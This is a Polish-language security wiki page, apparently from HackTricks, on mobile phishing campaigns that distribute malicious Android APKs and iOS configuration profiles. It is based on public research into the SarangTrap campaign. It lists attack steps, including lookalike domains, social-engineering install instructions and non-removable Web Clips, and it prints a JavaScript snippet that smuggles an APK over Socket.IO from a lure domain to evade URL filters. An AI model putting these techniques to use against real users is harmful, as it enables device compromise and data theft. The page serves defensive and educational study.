# <span class="translation-source-anchor" id="mobile-phishing--malicious-app-distribution-android--ios"></span>Mobilne kampanie phishingowe i dystrybucja złośliwych aplikacji (Android i iOS)

{{#include ../../banners/hacktricks-training.md}}

> [!INFO]
> Ta strona opisuje techniki wykorzystywane przez cyberprzestępców do rozpowszechniania **złośliwych plików APK na Androida** i **profili konfiguracji mobilnej dla systemu iOS** za pośrednictwem phishingu (SEO, inżynieria społeczna, fałszywe sklepy, aplikacje randkowe, itp.).
> Materiał opracowano na podstawie kampanii SarangTrap ujawnionej przez Zimperium zLabs (2025) oraz innych publicznych badań.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="attack-flow"></span>Przebieg ataku

1. **Infrastruktura SEO/phishingowa**
   * Zarejestruj dziesiątki podobnie wyglądających domen (randki, udostępnianie plików w chmurze, serwis samochodowy…).  
     – Użyj słów kluczowych w lokalnym języku i emoji w elemencie `<title>`, aby uzyskać wysoką pozycję w Google.  
     – Umieść *zarówno* instrukcje instalacji na Androidzie (`.apk`), jak i na iOS na tej samej stronie docelowej.
2. **Pobieranie pierwszego etapu**
   * Android: bezpośredni odnośnik do *niepodpisanego* pliku APK lub APK z „zewnętrznego sklepu”.  
   * iOS: `itms-services://` lub zwykły odnośnik HTTPS do złośliwego profilu **mobileconfig** (patrz niżej).
3. **Zachowanie Androida po instalacji**
   * Uruchamianie zależne od C2, nadużywanie uprawnień, omijanie zabezpieczeń przez droppery, zbieranie danych w tle i inne zachowania złośliwego oprogramowania po instalacji opisano na osobnej stronie poświęconej działaniom po przejęciu w przypadku złośliwego oprogramowania na Androida, poniżej.
4. **Metoda dostarczania na iOS**
   * Pojedynczy **profil konfiguracji mobilnej** może żądać `PayloadType=com.apple.sharedlicenses`, `com.apple.managedConfiguration` itp., aby objąć urządzenie nadzorem podobnym do „MDM”.  
   * Instrukcje wykorzystujące inżynierię społeczną:
     1. Otwórz Ustawienia ➜ *Profil pobrany*.
     2. Stuknij trzy razy *Zainstaluj* (zrzuty ekranu na stronie phishingowej).  
     3. Zaufaj niepodpisanemu profilowi ➜ atakujący uzyskuje uprawnienia do *Kontaktów* i *Zdjęć* bez weryfikacji w App Store.
5. **Ładunek Web Clip w systemie iOS (ikona aplikacji phishingowej)**
   * Ładunki `com.apple.webClip.managed` mogą **umieścić odnośnik phishingowy na ekranie początkowym** wraz z markową ikoną i etykietą.
   * Web Clips mogą działać **na pełnym ekranie** (ukrywając interfejs przeglądarki) i być oznaczone jako **niemożliwe do usunięcia**, co zmusza ofiarę do usunięcia profilu, aby pozbyć się ikony.<sup>[[3]](#references)</sup>
6. **Warstwa sieciowa**
   * Zwykły HTTP, często na porcie 80, z nagłówkiem HOST, takim jak `api.<phishingdomain>.com`.
   * `User-Agent: Dalvik/2.1.0 (Linux; U; Android 13; Pixel 6 Build/TQ3A.230805.001)` (brak TLS → łatwo wykryć).

## <span class="translation-source-anchor" id="android-malware-post-exploitation"></span>Złośliwe oprogramowanie Androida po eksploatacji

Informacje o technikach stosowanych po instalacji złośliwego oprogramowania na Androida, takich jak C2, nadużywanie ułatwień dostępu, nakładki, automatyzacja ATS, etapowe ładowanie DEX, płatne SMS-y i mechanizmy utrzymywania obecności, znajdziesz tutaj:

{{#ref}}
../basic-forensic-methodology/android-malware-post-exploitation.md
{{#endref}}

## <span class="translation-source-anchor" id="socketiowebsocket-based-apk-smuggling--fake-google-play-pages"></span>Przemycanie APK przez Socket.IO/WebSocket + fałszywe strony Google Play

Atakujący coraz częściej zastępują statyczne linki do APK kanałem Socket.IO/WebSocket osadzonym w przynętach przypominających Google Play. Ukrywa to adres URL ładunku, omija filtry adresów URL i rozszerzeń oraz zapewnia realistyczny proces instalacji.<sup>[[2]](#references)[[4]](#references)</sup>

Typowy przepływ działania klienta zaobserwowany w rzeczywistych atakach:

<details>
<summary>Fałszywy program pobierający z Play wykorzystujący Socket.IO (JavaScript)</summary>

```javascript
// Open Socket.IO channel and request payload
const socket = io("wss://<lure-domain>/ws", { transports: ["websocket"] });
socket.emit("startDownload", { app: "com.example.app" });

// Accumulate binary chunks and drive fake Play progress UI
const chunks = [];
socket.on("chunk", (chunk) => chunks.push(chunk));
socket.on("downloadProgress", (p) => updateProgressBar(p));

// Assemble APK client‑side and trigger browser save dialog
socket.on("downloadComplete", () => {
  const blob = new Blob(chunks, { type: "application/vnd.android.package-archive" });
  const url = URL.createObjectURL(blob);
  const a = document.createElement("a");
  a.href = url; a.download = "app.apk"; a.style.display = "none";
  document.body.appendChild(a); a.click();
});
```

</details>

Dlaczego omija proste zabezpieczenia:
- Nie ujawnia się żaden statyczny adres URL APK; ładunek jest odtwarzany w pamięci na podstawie ramek WebSocket.
- Filtry adresów URL, typów MIME i rozszerzeń blokujące bezpośrednie odpowiedzi .apk mogą nie wykryć danych binarnych przesyłanych przez WebSocket/Socket.IO.
- Roboty indeksujące i piaskownice URL, które nie obsługują WebSocketów, nie pobiorą ładunku.

Zobacz też materiały o technikach i narzędziach WebSocket:

{{#ref}}
../../pentesting-web/websocket-attacks.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Mroczna strona romansu: kampania wymuszeń SarangTrap](https://zimperium.com/blog/the-dark-side-of-romance-sarangtrap-extortion-campaign)
- [2] [Socket.IO](https://socket.io)
- [3] [Ustawienia ładunku Web Clips dla urządzeń Apple](https://support.apple.com/guide/deployment/web-clips-payload-settings-depbc7c7808/web)
- [4] [Trojan bankowy atakujący użytkowników Androida w Indonezji i Wietnamie](https://dti.domaintools.com/banker-trojan-targeting-indonesian-and-vietnamese-android-users/)

{{#include ../../banners/hacktricks-training.md}}
